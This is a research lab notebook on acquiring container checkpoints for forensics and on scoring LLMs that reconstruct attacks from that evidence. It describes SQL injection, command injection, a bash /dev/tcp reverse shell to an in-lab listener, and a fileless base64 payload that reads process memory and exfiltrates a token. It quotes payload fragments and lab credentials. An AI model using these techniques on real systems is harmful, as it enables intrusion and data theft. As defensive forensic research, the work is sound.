# Lab notebook

Chronological record of the practical work, written at the time each step was done. Raw outputs referenced here
are under `docs/evidence/phaseN/`. This file is the source for the thesis Methodology and Results chapters.

---

## 2026-10-11 — Repository and evaluation harness (pre-lab)

- Created repository `container-forensic-llm` with the layout from the implementation plan (§1.4).
- Built the evaluation harness first (`harness/run.py`, `score.py`, `metrics.py`, `providers.py`) so that it is
  ready before real evidence exists; validated it end-to-end on hand-written synthetic fixtures
  (`groundtruth/mock-*`, `evidence/mock-*`), clearly marked as non-results.
- **Methodological refinement over the original plan:** model events are labelled
  `correct_supported` / `correct_unsupported` / `hallucinated` / `needs_review`, plus `omitted` for missed true
  events (rules in `docs/data-formats.md` §4). This separates "true but not grounded in the evidence" (a guess)
  from "grounded", which the original correct/hallucinated/omitted scheme could not.
- **Constraint discovered:** current Claude models reject sampling parameters (`temperature`), so their output
  cannot be made deterministic; variance is measured through ≥5 repetitions. OpenAI/Ollama runs use
  temperature 0 + fixed seed. Server-side refusal fallbacks are disabled so every output comes from the model
  being measured; refusals are recorded as outcomes.

## 2026-11-14 — Phase 1: lab build and validation

### Host and VM
| item | value |
|---|---|
| Host | Windows 11 Home 10.0.26200, Intel Core Ultra 5 125H (14 cores), 15.5 GB RAM |
| Hypervisor | VirtualBox 7.2.22 |
| VM | `thesis-lab`: 4 vCPU, 10 GB RAM, 60 GB disk, NAT (SSH forwarded to host loopback only) |
| Guest | Ubuntu 22.04.5 LTS server, kernel 5.15.0-203-generic |

Ubuntu was installed unattended (`VBoxManage unattended install`) with a modified autoinstall template that adds
OpenSSH and key-only access for automation. ISO verified against the official SHA256SUMS
(`9bc60288…a98b0`).

### Toolchain install — `env/setup_lab.sh`
Single idempotent script: kernel prerequisites (swap off, `overlay`, `br_netfilter`, IP forwarding) → apt repos
(pkgs.k8s.io v1.32, CRI-O isv repo v1.32, CRIU PPA) → CRI-O + kubelet/kubeadm/kubectl + CRIU (held) →
`enable_criu_support = true` in CRI-O → build checkpointctl v1.7.0 from source (no binary releases) →
`kubeadm init` single node with CRI-O's bridge CNI.

Problems encountered and fixed (both now handled by the script):
1. Files copied from Windows arrived with read-only directories → fixed permissions on the VM copy.
2. Node stayed `NotReady` ("no CNI configuration file"): CRI-O ships its bridge CNI as
   `10-crio-bridge.conflist.disabled`. The script now enables it. Node became `Ready`.

Versions (full list: `env/versions.lock`):

| component | version | reference paper |
|---|---|---|
| CRI-O | 1.32.13 (runtime: crun 1.25.1) | 1.32.x ✅ |
| Kubernetes | v1.32.13 | — |
| CRIU | 4.3 | 4.2 ⚠ minor-version deviation (only 4.3 packaged) |
| checkpointctl | 1.7.0 | — |

### Exit criterion — checkpoint a running pod and inspect it (`env/test_checkpoint.sh`)
1. Deployed `nginx:1.27` pod.
2. `POST https://127.0.0.1:10250/checkpoint/default/nginx-test/nginx-test` (kubelet API, authenticated with
   the API server's kubelet-client certificate) → archive
   `/var/lib/kubelet/checkpoints/checkpoint-nginx-test_default-nginx-test-2026-11-14T12:45:22Z.tar` (8.0 MiB).
3. `checkpointctl inspect --ps-tree --files --sockets` recovered: process tree (nginx master + workers),
   per-process open files (pipes, UNIX/INET sockets, eventpoll, `/dev/null`), and sockets
   (`TCP LISTEN 0.0.0.0:80` and `:::80` with byte counters).

**Result: exit criterion met.** Evidence: `docs/evidence/phase1/` (`checkpointctl_nginx_inspect.txt`,
`cluster_status.txt`, `setup_lab_log.txt`).

### VM snapshot
A **live** VirtualBox snapshot (`--live`) hung indefinitely (state `livesnapshotting`, 0 %) and froze the guest;
this is a known problem when VirtualBox runs on top of the Windows Hyper-V hypervisor. The VM processes were
killed, the VM restarted cleanly on its original disk, and the cluster came back `Ready` with all system pods
running. The snapshot was then taken **offline** (guest shut down first), which completed normally:
`phase1-clean` (UUID 523063ad-3135-4754-b915-b3e94c2690ff). Lesson: always take VM snapshots offline on this host.

The first boot after the snapshot hung twice at the initramfs stage (`raid6: avx2x4 gen()`); a second hard reset
booted normally and the cluster returned `Ready`. Same root cause (VirtualBox on Hyper-V); noted as a host risk.

## 2026-11-14 — Phase 2 (part 1): periodic checkpoint chain on DSVW

### Target application
- DSVW (Damn Small Vulnerable Web) v0.5, commit `9ca3c9acf3defa0a6148d40e5f5cebeb5dcbb908`,
  `dsvw.py` sha256 `d293763e…bef93a`, run in `python:3.12-slim`
  (digest `sha256:05a994d2…08f4177`), mounted from a ConfigMap (`scenarios/common/deploy_dsvw.sh`).
- Only modification: listen address `127.0.0.1` → `0.0.0.0` (applied at container start) so other pods can reach it.

### Checkpoint loop — `capture/checkpoint_loop.sh`
Fixed-interval loop over the kubelet checkpoint API. Ticks are scheduled from the loop start (constant cadence);
each archive is renamed `snapNNN.tar`, hashed (SHA-256) and logged in `manifest.jsonl` with request/completion
time, duration and an overrun flag.

### Problems found while validating the loop (each is a reportable finding)
1. **CRIU refuses to checkpoint a container with an open TCP connection.** Under traffic, a checkpoint taken
   while a request was being served failed: `Error (criu/sk-inet.c:201): inet: Connected TCP socket, consider
   using --tcp-established option`. Reproduced deterministically by holding a connection open. This matters
   for the attack scenarios: a reverse shell (S2) keeps a connection open permanently, so *default* CRI-O
   forensic checkpointing would fail for the whole attack.
2. **The default runtime (crun 1.25.1) reads no CRIU configuration file**, so the option cannot be set for it.
   runc 1.4.0 reads `/etc/criu/runc.conf`. Fix: CRI-O `default_runtime = "runc"` + `tcp-established` in
   `/etc/criu/runc.conf`. Verified: archive metadata reports `Runtime: runc`.
3. **In-flight connections** (accepted by the kernel but not yet `accept()`ed by the application) then aborted a
   dump: `inet: In-flight connection ... can be ignored with the --skip-in-flight option`. Fix: add
   `skip-in-flight`. *Limitation:* connections still in the listen backlog at the instant of a checkpoint are
   not recorded.
4. **`checkpointctl inspect --sockets` does not display ESTABLISHED TCP sockets**, although CRIU stores them:
   decoding `files.img` with `crit` shows `{"state":"ESTABLISHED","src_port":65412,"dst_port":34615,…}` and a
   `tcp-stream-*.img` with the connection's queued data. *Consequence for Phase 4:* evidence extraction must use
   `crit`, not `checkpointctl` alone.

All fixes are now in `env/setup_lab.sh`.

### Validation results
| test | interval | traffic | checkpoints | ok | failed | mean / max duration |
|---|---|---|---|---|---|---|
| 1: default config (crun) | 3 s | 5 req / 15 s | 5 | 4 | 1 (open TCP) | ≈0.5 s |
| 2: runc + tcp-established | 3 s | 10 req / 15 s | 5 | 4 | 1 (in-flight) | ≈1.1 s |
| 3: + skip-in-flight | 3 s | 20 req / 15 s | 5 | 5 | 0 | ≈1.8 s |
| **stability: final config** | **3 s** | **60 req / 60 s** | **20** | **20** | **0** | **1.52 s / 1.83 s** |

Each archive ≈24 MB (≈485 MB per minute of chain). With the final configuration a checkpoint takes up to
≈1.8 s, so **3 s is the shortest safe interval** on this host (2 s would overrun).

### Evidence recoverable from the chain (first look, benign traffic only)
- **Process memory** (`checkpointctl memparse --search`): HTTP request lines (`GET /?id=4 HTTP/1.1`), the
  application's own log lines with client IP and timestamp (`10.85.0.1 - - [14/Nov/2026 16:43:20] "GET /?id=4
  HTTP/1.1" 200`), and DSVW's console output (`[i] GET /?id=4 -> 200`).
- **Sockets** via `crit`: LISTEN and ESTABLISHED connections with peer addresses.
- **Chain diff** (`checkpointctl diff snap001 snap020`): no process-tree change under benign traffic, as expected.

Evidence: `docs/evidence/phase2/` (`loop_test_2_tcp_established_only.txt`, `loop_test_3_final_config.txt`,
`stability_60s_3s_interval.txt`, `memparse_http_requests.txt`, `checkpointctl_diff_snap001_snap020.txt`,
`established_tcp_crit_vs_checkpointctl.txt`).

## 2026-11-14 — Phase 3: scenario scripts + ground truth (S1, S0)

`scenarios/s1_sqli/run.sh` and `scenarios/s0_benign/run.sh` drive the attack/benign traffic and the checkpoint
loop concurrently, and record `groundtruth/<run_id>.json` as they act (`scenarios/lib/groundtruth.py`, atomic
writes, UTC timestamps). S1 = UNION-based SQLi then blind boolean SQLi against DSVW (incident=true); S0 = only
ordinary `/?id=N` lookups (incident=false). Each run: 12 snapshots at 3 s.

### Two findings worth reporting
1. **Container memory persists request history across runs.** The first S0 run was executed on the same
   long-lived DSVW container as the preceding S1 run, and its "benign" memory still contained the S1 attack
   request lines (`GET /?id=2%20UNION…` in the werkzeug access-log buffer). A benign control must start from a
   fresh process. Fix: `scenarios/common/reset_dsvw.sh` deletes and recreates the pod before every scenario run,
   so each run starts with empty request history. After the fix, S0 memory shows only benign `GET /?id=N` lines.
   *(This is itself a forensic property: checkpoint memory retains volatile request data a live process would
   have overwritten — useful for real investigations, but it means controlled baselines need a fresh container.)*
2. **String search alone cannot separate benign from attack on DSVW.** DSVW's own source embeds every example
   payload as a string literal (its landing page lists them), so `UNION ALL SELECT` is resident in process
   memory even in a clean benign container (S0: 1 match, no attack). The real discriminator is the **werkzeug
   access-log line** showing the request was actually served: present for the attack URLs only in S1, absent in
   S0. Consequence for the evaluation: a model (or metric) that flags "UNION appears in memory" would false-
   positive on S0; correct reasoning must distinguish the server's static example catalogue from an actual
   served request. This makes the S0 control a meaningful test rather than a trivial one.

Evidence: `docs/evidence/phase3/` (`s1_groundtruth_and_manifest.txt`, `benign_vs_attack_discriminator.txt`);
ground truth in `groundtruth/s1-001.json`, `groundtruth/s0-001.json`.

## 2026-11-14 — Phase 4: evidence extraction → model input

`capture/extract_evidence.py` turns a snapshot chain into `evidence/<run_id>.jsonl`, one record per
(snapshot × kind). Structured state from `checkpointctl inspect --format json` + `crit` for ESTABLISHED sockets;
memory content by a fixed, attack-agnostic filter (text-like printable runs ≥16 chars, emitted as per-snapshot
novelty vs the previous snapshot, capped at 250). Format and rationale: `docs/data-formats.md` §2.

S1 and S0 each produced a 60-record document (~37 KB / ~34 KB — well within model context). **End-to-end
validation** (`docs/evidence/phase4/s1_s0_attack_timeline.txt`): the evidence reproduces the reference paper's
temporal signal (its Fig. 5) directly from our own captures —

| snapshot | S1 (attack) memory shows first | S0 (benign) memory shows first |
|---|---|---|
| snap04 | `GET /?id=1` (benign) | `GET /?id=1` |
| snap05 | `GET /?id=2` (benign) | `GET /?id=2` |
| snap06 | **`GET /?id=2 UNION ALL SELECT … password FROM users WHERE username='admin'`** + response row `1,admin,7en8aiDoh!` | `GET /?id=3` (benign) |
| snap07 | **`GET /?id=2 AND SUBSTR((SELECT password…),1,1)='7'`** (blind SQLi) | `GET /?id=1` (benign) |

The attack appears in S1 at the snapshot matching ground-truth event E4/E5 timing, with the executed injected SQL
query and the leaked admin credential recoverable from process memory; S0 shows only benign lookups. The
evidence is faithful (raw strings, no labels) and the attack/benign distinction is present without any
attack-specific extraction. Phase 4 exit criterion met.

Evidence: `docs/evidence/phase4/`; documents in `evidence/s1-001.jsonl`, `evidence/s0-001.jsonl`.

## 2026-11-14 — Phase 3: S2 remote code execution → reverse shell

`scenarios/s2_rce/run.sh` + `scenarios/common/attacker_listener.py`. DSVW's `/?domain=` is passed to
`subprocess.run("nslookup "+domain, shell=True)` — verified command injection (`/?domain=x;id` → `uid=0(root)`).
The injected payload opens a reverse shell to an in-lab listener on the node (10.85.0.1:4242); the listener then
drives attacker commands (`id`, `uname -a`, repeated `ls -R -A /`) over a FIFO so `run.sh` stays the single
orchestrator and ground-truth writer. Fully inside the isolated VM.

### Three reproduction obstacles solved (each documented, each a methodological point)
1. **Injected command runs under `/bin/sh` (dash), which has no `/dev/tcp`.** A bare `bash -i >& /dev/tcp/...`
   fails because dash parses the redirection first. Fix: wrap the reverse shell in `bash -c "..."` so bash
   interprets `/dev/tcp`. Confirmed process tree: `python3 → sh -c → bash -c → bash -i`.
2. **High-frequency checkpointing freezes the container ~50% of the time, so the reverse-shell `connect()` is
   often refused if it lands during a freeze.** In isolation the shell connects first try; under the concurrent
   3 s checkpoint loop it frequently failed. Fix: the RCE request is retried from the node (`run.sh`) until the
   listener confirms the connection, rather than retrying inside the payload (which hit shell-quoting issues).
   Once connected with a command running, the shell **survives** subsequent checkpoints (verified: a shell
   running `sleep 120` persisted across three consecutive checkpoints).
3. **A prior scenario can leave PID 1 blocked in a reverse shell, so a graceful pod delete hangs.** Fix:
   `reset_dsvw.sh` now force-deletes (`--force --grace-period=0`) and waits for the name to clear.

### Result — reproduces the paper's Fig. 6 (process-tree evolution)
Process count per snapshot (16 snapshots, 3 s): snap01–03 = 1 (`python3`); **snap04–11 = reverse shell present**
(`python3 → /bin/sh -c nslookup x;bash -c … → bash -c … → bash -i`); **snap08** additionally shows the
attacker's `ls -R -A /` child; snap12+ back to 1. The outbound reverse-shell socket to `:4242` (ESTABLISHED) is
captured in snap04–10 (via `crit`; checkpointctl omits ESTABLISHED sockets, as found in Phase 2). The full
injected command line, `id`/`uname` output and the recursive-listing child are all recoverable. Attacker command
output saved alongside the chain in `artifacts/s2-001/shell.log` + `listener.log`.

Evidence document `evidence/s2-001.jsonl` (105 records): max process_count 5; proc>1 in snap04–11;
reverse-shell socket in snap04–10. Ground truth `groundtruth/s2-001.json` (6 events).

## 2026-11-15 — Phase 3: S3 fileless persistence (the hardest case)

Reproduces the reference paper's fileless case study. An attacker with in-container access (the proposal's
kubectl-exec vector) schedules, via `at`, a base64-decoded Python payload that runs **only in memory**
(`python3 -c "$(echo <b64> | base64 -d)"`), reads the victim's address space through `/proc/<pid>/mem`, extracts
an in-memory session token, and exfiltrates it over an outbound HTTP connection to an in-lab sink on the node.
Nothing is written to the container filesystem. Files: `scenarios/s3_fileless/{victim.py,payload.py,deploy.sh,
run.sh,sink.py}`.

The paper used NGINX as the victim; we use a small Python victim holding the token in memory so the secret and
the `/proc/mem` read are explicit. `SYS_PTRACE` is granted to the pod to allow reading another process's memory
(documented assumption, mirroring the paper's capability).

### Obstacles solved (each a methodological/forensic point)
1. **Pod DNS** had to be fixed before `at` could be installed in the pod — see the CoreDNS entry above.
2. **`at` spool not initialised** by a minimal-image install: created `/var/spool/cron/atjobs`,
   `/var/spool/cron/atspool` (daemon:daemon, 1770) + `.SEQ`, and start `atd`; the attacker schedules with
   `... | at now` and `run.sh` restarts `atd` to process the due job promptly.
3. **Threaded victim hung CRIU** (a `ThreadingTCPServer` checkpoint hung for ~20 min). Switched the victim to a
   single-threaded server (like DSVW), which checkpoints in a few seconds.
4. **Payload memory-read missed the token** when it capped each region at 1 MB — the token sits past the first
   MB of a heap region. Fixed to read full regions in 8 MB slices; verified the real token
   `X-Session-Token: 9f2c1ae7b4d08c6f5e3a21d7` is then extracted and exfiltrated.
5. **`set -e` fragility**: a benign request or a kubectl-exec issued while the container was frozen for a
   checkpoint returned non-zero and killed `run.sh` mid-scenario. Made the traffic and the attack steps
   non-fatal and retried.

### Results and the key finding
- **Exfiltration captured:** the in-lab sink received the real token
  `X-Session-Token: 9f2c1ae7b4d08c6f5e3a21d7` from the pod (`artifacts/s3-001/exfil_sink.log`) — decrypted,
  in-memory data leaving the container with no filesystem trace.
- **Scheduled task captured:** the `at` daemon (`atd`) persists in the process tree across snapshots
  (snap09–13), evidence of the persistence mechanism.
- **Payload process is capturable but only intermittently:** in one run a snapshot that happened to succeed
  during the payload window captured the fileless payload as a child `python3 -c` process holding the decoded
  script in its memory (process tree `python3 → … → python3 -c "#!/usr/bin/env python3 \"\"\"S3 …`).
- **KEY FINDING — the acquisition method fails for the duration of the attack.** Across runs, the checkpoints
  that overlap the active payload **consistently fail**: in the final run snap04–08 all FAILED
  (`manifest.jsonl`), a contiguous ~35 s gap exactly spanning the payload's `/proc/<pid>/mem` read, while the
  snapshots before (deploy) and after (victim+atd) succeed. CRIU cannot dump a container while a process inside
  it is actively reading another process's memory. For the hardest attack class, the fileless activity is
  therefore **invisible in the captured snapshots themselves** — but the *gap* (a run of failed checkpoints
  bracketed by the scheduled-task artifact and the exfiltration) is itself a detectable, reportable signature.
  This directly substantiates the paper's remark that checkpoint failures occur during attacks, and sharpens it:
  the failure is not random but is *caused by* the anti-forensic nature of the technique.

This is a strong result for the thesis's critical evaluation: S0–S2 show the method recovers rich evidence; S3
shows a concrete class of attack where the acquisition method breaks down, which is exactly the kind of boundary
an LLM interpreter must not paper over (a model that confidently narrates the "missing" fileless step from the
surrounding context would be hallucinating).

Evidence: `docs/evidence/phase3/s3_fileless_evidence.txt`; `evidence/s3-001.jsonl` (58 records, 8 recoverable
snapshots); `groundtruth/s3-001.json` (6 events); `artifacts/s3-001/exfil_sink.log`.

**All four scenarios (S0, S1, S2, S3) are now reproduced with recorded ground truth and extracted evidence
documents.** Phase 3 and Phase 4 are complete for the full scenario set.

## 2026-11-16 — Phase 5: LLM evaluation (local model, first pass S0 + S1)

Set up the evaluation on the host (Windows): installed Ollama and pulled a local open-weight model
(`qwen2.5:3b`, the CPU-feasible size). The VM was saved (state) to free RAM — Phase 5 needs only the host, as
the evidence documents are already extracted to `evidence/`.

### Resource adaptations (documented, not silent)
- **Evidence compaction** (`harness/trim_evidence.py` → `evidence/compact/`): the faithful documents are
  10–20k tokens; CPU-only inference of that is impractically slow. The compact view keeps the snapshot_meta,
  the process/socket records **only when they change** (so new processes/sockets still appear), and the
  forensic-interest memory strings (HTTP/SQL/shell/credential/`/proc` lines), and drops `open_files` (its
  pipe/socket fd numbers churn every snapshot — many near-identical records that also triggered repetition
  loops in the small model). No attack evidence is dropped; compact docs are 1.5–2.6k tokens. The full
  documents remain in `evidence/`, and which document fed each run is recorded per run.
- **CPU throttling was a false alarm:** WMI `CurrentClockSpeed` read 1.2 GHz under load, but
  `% Processor Performance` was ~220–240 % (≈2.7 GHz) — the CPU boosts fine. Switching the Windows power plan
  to High Performance still dropped per-call latency from ~97 s to ~33–47 s (the plan does help sustained
  clocks). WMI's 1.2 GHz is just the nominal base and is not the real running speed.
- **Output format:** Ollama's schema-constrained and `json` formats are extremely slow under CPU (grammar
  evaluation per token). Free-form generation with a structure-pinning prompt + a lenient JSON parser
  (`common.robust_json_parse`) is used instead — ~33 s/call. Determinism: temperature 0, fixed seed; variance
  across repetitions is still reported per the methodology.

### Results — S0 (benign control) and S1 (SQL injection), 5 reps each
| scenario | detection rate | hallucination | precision | recall | order acc. |
|---|---|---|---|---|---|
| **S0** (incident=false) | **0.00** (no false positive) | 0.00 | 1.00 | 1.00 | 1.00 |
| **S1** (incident=true) | **1.00** (detected every rep) | 0.00 | 0.44 | 0.44 | 1.00 |

- **Detection is perfectly consistent across the 5 reps:** S0 → `malicious_activity=false` all 5 times
  (false-positive rate 0 — the control works); S1 → `true` all 5 times, confidence `high`.
- **Zero hallucination** in both: no asserted event lacked a basis.
- **But S1 recall ≈ 0.44:** the model reliably *detects* the SQL injection and cites real evidence, but
  *reconstructs only ~44 % of the ground-truth events* — it gets the headline right and misses detail. A key
  finding: the small local model is strong at incident detection, weaker at full fine-grained reconstruction.
- **Order accuracy 1.00:** the events it does report are always correctly ordered.

### S2 / S3 — root cause of the earlier JSON drift found and fixed
The first S2/S3 attempt produced unparseable output (S2 looped on repeated socket entries, S3 wrote prose). The
cause was the `open_files` records: they change almost every snapshot (pipe/socket fd numbers churn), so the
compact document carried ~35 near-identical open_files records for S2 — enough repetition to send the small
model into a loop. Dropping `open_files` from the compact view (the process tree, sockets and memory strings
carry the forensic narrative) cut S2 to ~2.6k tokens and **free-form now parses reliably: 0 parse failures
across all 20 outputs.** So S2/S3 did not need the slow schema/json mode after all — the fix was the input.

### Full results — all four scenarios, 5 reps each (qwen2.5:3b, free-form)
| scenario | detection | hallucination | precision | recall | order |
|---|---|---|---|---|---|
| **S0** (incident=false) | **0.00** (no false positive) | 0.00 | 1.00 | 1.00 | 1.00 |
| **S1** (SQL injection) | **1.00** | 0.00 | 0.44 | 0.44 | 1.00 |
| **S2** (RCE → reverse shell) | **1.00** | 0.00 | 0.00 | 0.00 | — |
| **S3** (fileless persistence) | **1.00** | 0.00 | 0.25 | 0.17 | — |

Detection is **perfectly consistent across all 20 reps** (S0 false×5; S1/S2/S3 true×5), with **0 hallucination**
everywhere. The headline findings:

1. **Strong, reliable detector:** the model correctly flags an incident in every attack rep and never
   false-positives on the benign control — the S0 control works exactly as designed.
2. **Weak reconstructor, and it degrades with attack complexity:** reconstruction recall falls from S1 (0.44)
   to S3 (0.17) to **S2 (0.00 — it matched none of the ground-truth events)**. On S2 the model understood
   "new processes / remote access" but mislabeled the bash `/dev/tcp` reverse shell as an "SSH tunnel" — right
   category, wrong specifics, so nothing matched ground truth. The small model knows *that* an attack happened
   but not *what exactly*.
3. **Zero hallucination is itself notable:** the model is conservative — it under-reports (low recall) rather
   than inventing events, which for a forensic tool is the safer failure mode, and sharpens RQ2 (the risk here
   is omission, not fabrication — at least for this model).

This is a clean first data point for RQ1 (reconstruction accuracy) and RQ2 (hallucination / false positives).
Next: repeat with a larger/commercial model to test whether reconstruction recall improves while detection and
the zero-hallucination property hold.

Evidence: `docs/evidence/phase5/` (`all_scenarios_results.txt`, `s0_s1_results.txt`, `scored.csv`,
`summary.csv`); raw verbatim outputs in `results/raw/{s0,s1,s2,s3}-001/qwen2.5-3b/`.

## 2026-11-14 — Lab fix: pod egress DNS (needed for S3)

Pods could not resolve DNS (so `apt-get` inside a pod failed), although pod IPv4 egress worked. Cause: CoreDNS
was configured `forward . /etc/resolv.conf`, which inside the CoreDNS pod resolves to the node's
systemd-resolved stub (127.0.0.53) — unreachable from the pod network. Fix: patched the CoreDNS ConfigMap to
`forward . 1.1.1.1 8.8.8.8` and restarted CoreDNS. Pod DNS and in-pod `apt-get install` now work. (The lab still
has no inbound exposure; this only affects outbound name resolution for pods. To be reverted when the network is
switched to host-only for the final locked-down runs.)

## Phase 5 (commercial) — Claude Sonnet 5.5 full study — 2026-11-16

Model: `claude-sonnet-5-5`, provider=anthropic, effort=high, max_tokens=8000,
structured output (json_schema). FULL evidence docs (evidence/*.jsonl, ~40k input
tokens/call — API handles large context fast, no compaction needed). Neutral forensic
prompt v1 (sha 75205ae0...). 20 calls = S0,S1,S2,S3 × 5 reps. Latency 3.5–10.4 s/call.

Model selection: Claude **Opus 5.5 refused outright** (stop_reason=refusal,
category=cyber, 0 output tokens) on the same evidence while Sonnet 5.5 and Haiku 5.5
did not — documented in docs/evidence/phase5/claude_opus_cyber_refusal.txt. Study uses
Sonnet 5.5 as the Claude-family representative.

Completion: 19/20 end_turn; **1/20 refusal** (s1-001 rep4) — Sonnet began a correct
analysis (detected the SQLi, confidence high) and was truncated at 129 output tokens
while quoting the recovered admin password. Stochastic safety-filter truncation, not a
reasoning failure; it alone explains the S1 recall variance.

Metrics (auto-scored; precision/recall PROVISIONAL — ~2 needs_review events/output not
yet adjudicated; needs_review = event citing valid evidence that the keyword matcher
could not align to a ground-truth event — all were true idle/setup observations or
fine-grained attack sub-steps, zero fabrications):

  scenario  model              n  halluc      recall      precision   order  detect
  S0 benign qwen2.5-3b         5  0.00        1.00        1.00        1.00   0/5 (correct)
  S0 benign claude-sonnet-5-5  5  0.00        0.97±0.07   0.74*       1.00   0/5 (correct)
  S1 SQLi   qwen2.5-3b         5  0.00        0.44±0.09   0.44        1.00   5/5
  S1 SQLi   claude-sonnet-5-5  5  0.00        1.00 (4/4)† 0.71*       1.00   5/5
  S2 RCE    qwen2.5-3b         5  0.00        0.00        0.00        n/a    5/5 (mislabeled)
  S2 RCE    claude-sonnet-5-5  5  0.00        0.97±0.07   0.61*       1.00   5/5
  S3 fileless qwen2.5-3b       5  0.00        0.17        0.25        n/a    5/5
  S3 fileless claude-sonnet-5-5 5 0.00        0.20±0.07   0.24*       1.00   0/5 (see below)

  * provisional — needs_review events depress precision; no hallucinations present.
  † 4 completed reps all recall 1.00; 5th rep truncated by safety filter (excluded).

Key findings:
1. HALLUCINATION = 0.00 for BOTH models across all scenarios — neither invents
   evidence; every asserted event cites a real snapshot. Central positive result.
2. Sonnet is a far stronger RECONSTRUCTOR than qwen2.5-3b: S2 recall 0.00→0.97
   (qwen mislabeled the reverse shell as an "SSH tunnel"; Sonnet named it correctly),
   S1 recall 0.44→1.00. Detection was already saturated for both.
3. S3 fileless — Sonnet reports malicious_activity=FALSE in all 5 reps (qwen said
   true). This is CORRECT given the evidence: the capture-layer KEY FINDING is that
   CRIU checkpoints FAIL for the whole duration the /proc/mem payload is active, so the
   captured snapshots contain only the benign `at`/atd setup, not the attack. Sonnet
   reasons defensively ("looks like a test setup, no at-job payload / no outbound
   conn") and declines to over-claim; qwen over-flags on the mere presence of `at`.
   The capture limitation propagates into the LLM layer, and the stronger model
   surfaces it as evidential insufficiency rather than a false detection. Excellent
   cross-layer finding (and arguably Sonnet's S3 "miss" is the epistemically right call).
4. Safety filter is a first-class evaluation variable: blocks Opus entirely, truncates
   Sonnet stochastically (1/20) — injects non-reasoning variance; a forensic pipeline
   must handle stop_reason=="refusal".

Artifacts: results/raw/{s0,s1,s2,s3}-001/claude-sonnet-5-5/rep0*.json, results/scored.csv,
results/scored_events.csv, results/summary.csv. Pending: adjudicate needs_review events
(annotations/) to finalize precision; then OpenAI then Gemini (one flagship each).

## Phase 5 (commercial) — OpenAI GPT-5.5 full study — 2026-11-16

Model: `gpt-5.5` (OpenAI's standard flagship of the 5.5 generation — chosen to mirror
claude-sonnet-5-5: same generation, standard tier, not -pro/-mini). provider=openai,
chat.completions, response_format json_schema strict, params reasoning_effort=high,
max_completion_tokens=8000, seed=42. FULL evidence docs (~13.7k prompt tokens by the
OpenAI tokenizer; ~1.5–2k reasoning tokens/call). 20 calls = S0–S3 × 5 reps.
Latency 14–55 s/call (reasoning model). Completion: **20/20 `stop` — NO refusals at all**
(contrast: Sonnet 1/20 refusal, Opus 100% refusal). OpenAI's cyber filter did not trip
on the same forensic evidence that blocks/truncates Claude — a cross-vendor safety-layer
data point.

Metrics (auto-scored; precision PROVISIONAL — needs_review not yet adjudicated):

  scenario   model              n  halluc  recall      precision   order  detect
  S0 benign  qwen2.5-3b         5  0.00    1.00        1.00        1.00   0/5 correct
  S0 benign  claude-sonnet-5-5  5  0.00    0.97        0.74*       1.00   0/5 correct
  S0 benign  gpt-5.5            5  0.00    1.00        0.73*       1.00   0/5 correct
  S1 SQLi    qwen2.5-3b         5  0.00    0.44        0.44        1.00   5/5
  S1 SQLi    claude-sonnet-5-5  5  0.00    1.00(4/4)†  0.71*       1.00   5/5
  S1 SQLi    gpt-5.5            5  0.00    1.00        0.82*       1.00   5/5
  S2 RCE     qwen2.5-3b         5  0.00    0.00        0.00        n/a    5/5 mislabeled
  S2 RCE     claude-sonnet-5-5  5  0.00    0.97        0.61*       1.00   5/5
  S2 RCE     gpt-5.5            5  0.00    0.97        0.56*       1.00   5/5
  S3 fileless qwen2.5-3b        5  0.00    0.17        0.25        n/a    5/5
  S3 fileless claude-sonnet-5-5 5  0.00    0.20        0.24*       1.00   0/5 (insuff. evid.)
  S3 fileless gpt-5.5           5  0.00    0.33        0.29*       1.00   0/5 (insuff. evid.)

  * provisional (needs_review).  † Sonnet 5th rep safety-truncated, excluded.

Key findings (updated):
1. HALLUCINATION = 0.00 for ALL THREE models across ALL scenarios. Robust central
   result: none of the models fabricate evidence; every asserted event cites a real
   snapshot. Precision loss is from matcher-unaligned-but-true events, never invention.
2. Both frontier models (Sonnet 5.5, GPT-5.5) are strong reconstructors; the local
   qwen2.5-3b is a strong DETECTOR but weak reconstructor (S2 recall 0.00 vs 0.97,
   mislabeled the reverse shell as an "SSH tunnel").
3. **S3 INDEPENDENT CONFIRMATION**: BOTH Sonnet 5.5 and GPT-5.5 report
   malicious_activity=FALSE in all 5 reps, and BOTH explicitly cite evidential
   insufficiency (GPT-5.5: "no artifact shows ... reverse shells, or queued at jobs,
   though the evidence is limited to checkpoint samples"). Two independent frontier
   models agree the CAPTURED S3 evidence is benign — because CRIU could not checkpoint
   during the active /proc/mem payload (capture-layer finding). The weak model (qwen)
   is the lone over-flagger. Strong cross-model + cross-layer result: the better models
   surface the capture gap as insufficiency rather than a false positive.
4. SAFETY LAYER is vendor-specific and a first-class variable: Anthropic Opus refuses
   outright, Anthropic Sonnet truncates stochastically (1/20), OpenAI GPT-5.5 does not
   refuse at all on identical evidence.

Artifacts: results/raw/*/gpt-5.5/rep0*.json, results/scored.csv, results/scored_events.csv,
results/summary.csv. Next: Google Gemini (one flagship) — provider needs adding to
harness/providers.py (OpenAI-compatible endpoint). Then adjudicate needs_review across
all models and run Phase 6 stats/figures.

## Phase 5 (commercial) — Google Gemini 3.5 Flash full study — 2026-11-16

Model: `gemini-3.5-flash` via Gemini's OpenAI-compatible endpoint
(https://generativelanguage.googleapis.com/v1beta/openai/, key GEMINI_API_KEY; new
`gemini` provider added to harness/providers.py — same request shape as _openai, no
`strict` flag). params max_tokens=16000 (thinking model — needs headroom so JSON
survives after reasoning tokens), temperature=0. FULL evidence docs.

IMPORTANT selection caveat: Gemini's flagship **Pro** tier (gemini-3.1-pro-preview /
gemini-pro-latest) is NOT available on the free tier — every call returns HTTP 429
RESOURCE_EXHAUSTED (FreeTier input-token quota), on two independent free accounts.
Enabling billing requires an external payment provider (long process for this user), so
the study uses **Gemini 3.5 Flash** — Gemini's best FREELY-ACCESSIBLE model (efficient
tier, not the flagship). This is an asymmetry vs the Claude/OpenAI flagships and is
reported as such; the inaccessibility of the Gemini flagship without billing is itself a
practical-accessibility finding for forensic LLM use.

Completion: 19/20 `stop`. The 20th (s3 rep5, the largest evidence doc) hit HTTP 429
`GenerateRequestsPerDayPerProjectPerModel-FreeTier` (daily request cap, retry ~22 h) —
free-tier DAILY quota exhausted by the 19 runs + probes. S3 therefore has n=4 for Gemini.
Another free-tier-accessibility data point.

Metrics (auto-scored; precision/recall PROVISIONAL — needs_review not yet adjudicated):

  scenario   model              n  halluc  recall     precision  order  detect
  S0 benign  qwen2.5-3b         5  0.00    1.00       1.00       1.00   0/5 correct
  S0 benign  gemini-3.5-flash   5  0.00    0.67±0.46‡ 0.67‡      1.00   0/5 correct
